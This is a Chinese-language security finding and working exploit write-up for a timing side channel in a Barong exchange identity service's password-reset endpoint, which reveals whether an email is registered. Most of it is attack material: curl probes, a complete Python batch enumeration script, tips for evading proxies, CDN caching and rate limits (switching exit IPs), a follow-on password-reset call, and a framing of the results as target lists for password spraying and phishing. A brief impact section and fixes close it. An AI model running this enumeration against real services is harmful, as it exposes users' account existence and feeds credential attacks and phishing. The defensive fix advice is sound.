# Barong 密码重置接口 x-runtime 耗时差 → 账号存在性 oracle

## 结论

`POST /api/v2/barong/identity/users/password/generate_code` 匿名可调、无验证码，
对**任何**邮箱一律返回 `HTTP 201` + `content-length: 3` + body `201`。
但服务端内部两条分支不同：

```ruby
# barong-2.6  app/api/v2/identity/users.rb（分支语义，非原文照录）
return status 201 if current_user.nil?      # 不存在账号：早返回
# 存在账号：生成 RS256 JWT reset token + 写缓存 + 发事件/邮件
```

因此 `x-runtime`（应用侧）与 `x-envoy-upstream-service-time`（Envoy 侧）稳定分层：
不存在 ≈ 2.3ms，存在 ≈ 5~17ms。响应体、状态码、长度完全一致，**只有耗时头可区分**。

## 前置条件

1. 能直连目标（本环境需 `curl --noproxy '*'`，否则本机代理会污染时间）。
2. 无需任何 Cookie / Token / 验证码。
3. 先确认验证码关闭：
   ```bash
   curl --noproxy '*' -sS https://TARGET/api/v2/barong/identity/configs
   # {"captcha_type":"none","signup_captcha_type":"turnstile",...}
   ```
   `captcha_type=none` 表示密码重置链路不需要验证码（signup_captcha_type 只约束注册）。

## 手工对照（两发）

```bash
T=https://TARGET
U=$T/api/v2/barong/identity/users/password/generate_code

# A. 随机不存在邮箱（基线）
curl --noproxy '*' -sS -D - -o /dev/null -X POST "$U" \
  -H 'Content-Type: application/json' \
  -d '{"email":"zz_nonexistent_4711@example.invalid"}'
# 期望：HTTP/2 201, content-length: 3
#       x-runtime: 0.0023  x-envoy-upstream-service-time: 2

# B. 候选邮箱
curl --noproxy '*' -sS -D - -o /dev/null -X POST "$U" \
  -H 'Content-Type: application/json' \
  -d '{"email":"admin@example.com"}'
# 若存在：HTTP/2 201, content-length: 3（完全相同）
#       x-runtime: 0.005~0.010  x-envoy-upstream-service-time: 8~10
```

判据（两者同时满足才认）：

- body/状态码/长度完全同质（说明接口不回显存在性）；
- 候选的 `x-runtime` 中位数 ≥ 基线中位数的 **2 倍**，且两组的重复测量区间不重叠。

## 批量脚本

```python
#!/usr/bin/env python3
# barong_reset_timing_enum.py
# 用法: python3 barong_reset_timing_enum.py https://TARGET candidates.txt
import sys, time, random, statistics
import requests

BASE = sys.argv[1].rstrip('/')
CAND = sys.argv[2]
URL = BASE + "/api/v2/barong/identity/users/password/generate_code"
S = requests.Session()
S.trust_env = False          # 忽略环境代理，避免延迟污染
N = 3                        # 每邮箱采样次数
GAP = 0.4

def one(email):
    r = S.post(URL, json={"email": email}, timeout=20)
    rt = float(r.headers.get("x-runtime", "nan") or "nan")
    st = float(r.headers.get("x-envoy-upstream-service-time", "nan") or "nan")
    ok = (r.status_code == 201 and len(r.text) <= 3)
    return rt, st, ok

def probe(email):
    a, b, oks = [], [], []
    for _ in range(N):
        rt, st, ok = one(email)
        a.append(rt); b.append(st); oks.append(ok)
        time.sleep(GAP)
    return statistics.median(a), statistics.median(b), all(oks)

def baseline():
    e = "zz_nonexistent_%d@example.invalid" % random.randint(10000, 99999)
    return probe(e)

emails = [l.strip() for l in open(CAND) if l.strip() and not l.startswith('#')]
base_rt, base_st, base_ok = baseline()
print("[baseline] rt=%.6f envoy=%.3f ok=%s" % (base_rt, base_st, base_ok))

for e in emails:
    # 每个候选前后各测一次基线，取同轮较小值，抑制漂移
    b1, _, _ = baseline()
    rt, st, ok = probe(e)
    b2, _, _ = baseline()
    ref = min(b1, b2)
    ratio = rt / ref if ref > 0 else 0
    verdict = "EXISTS" if (ratio >= 2.0 and ok) else "no"
    print("%-40s rt=%.6f envoy=%.3f ratio=%.2f %s" % (e, rt, st, ratio, verdict))
```

## 判读与常见坑

| 现象 | 含义 |
|---|---|
| 201/3B + rt≈2.3ms | 不存在（或已被早返回） |
| 201/3B + rt 5~17ms（≥2 倍基线） | 存在，走 JWT+缓存+通知分支 |
| 全部同值且方差极小 | 前置 CDN 掐掉了耗时头 / 命中缓存，本条不成立 |
| 出现 422 | 邮箱格式或校验失败，先修正格式再测 |
| 出现 429 / 403 | 触发风控，降速或换出口；不要继续硬打 |

失败常见原因：

- **代理污染**：requests 默认读 `http_proxy`，务必 `trust_env=False`；curl 加 `--noproxy '*'`。
- **基线不同轮**：冷启动、GC、同机其他请求会让基线漂移；必须同轮交替测基线。
- **只看单发**：单次抖动可到 ±50%，至少 3 发取中位数。
- **拿 body 判存在**：本接口 body 恒为 `201`，任何基于文本差异的判据都是误判。
- **CDN 边缘缓存**：若响应带 `cf-cache-status: HIT`，测到的是缓存时间，需换路径/加随机参数或直连源站。

## 后续（能走到哪一步）

- 本接口恒**不回显** reset token：token 是 RS256 JWT，仅通过邮件下发。
- 拿到能收信的账号才可能继续：
  ```bash
  curl --noproxy '*' -sS -X POST "$BASE/api/v2/barong/identity/users/password/confirm_code" \
    -H 'Content-Type: application/json' \
    -d '{"email":"<存在账号>","code":"<邮件验证码>","password":"<新口令>"}'
  ```
- 拿不到收件箱时，本条只能作为**账号枚举/后续口令喷洒与钓鱼的靶点清单**，不要对外宣称可接管。

## 影响面

低危但成本极低：无验证码、无频率门槛（实测 3 发/账号无封禁）、可批量判断任意邮箱是否为交易所注册用户，
为口令喷洒、钓鱼、社工与定向攻击提供确定的目标列表；对隐私合规（是否注册交易所）也构成泄露。

## 修复建议

- 无论账号是否存在，都执行同等代价的路径（固定耗时：统一做一次无意义 JWT 编码 + 异步投递），
  或对不存在账号也创建 token 并丢弃；
- 在网关/应用层移除或统一 `x-runtime`、`x-envoy-upstream-service-time` 等内部耗时头；
- 对该接口加验证码与按 IP/邮箱的严格限速。
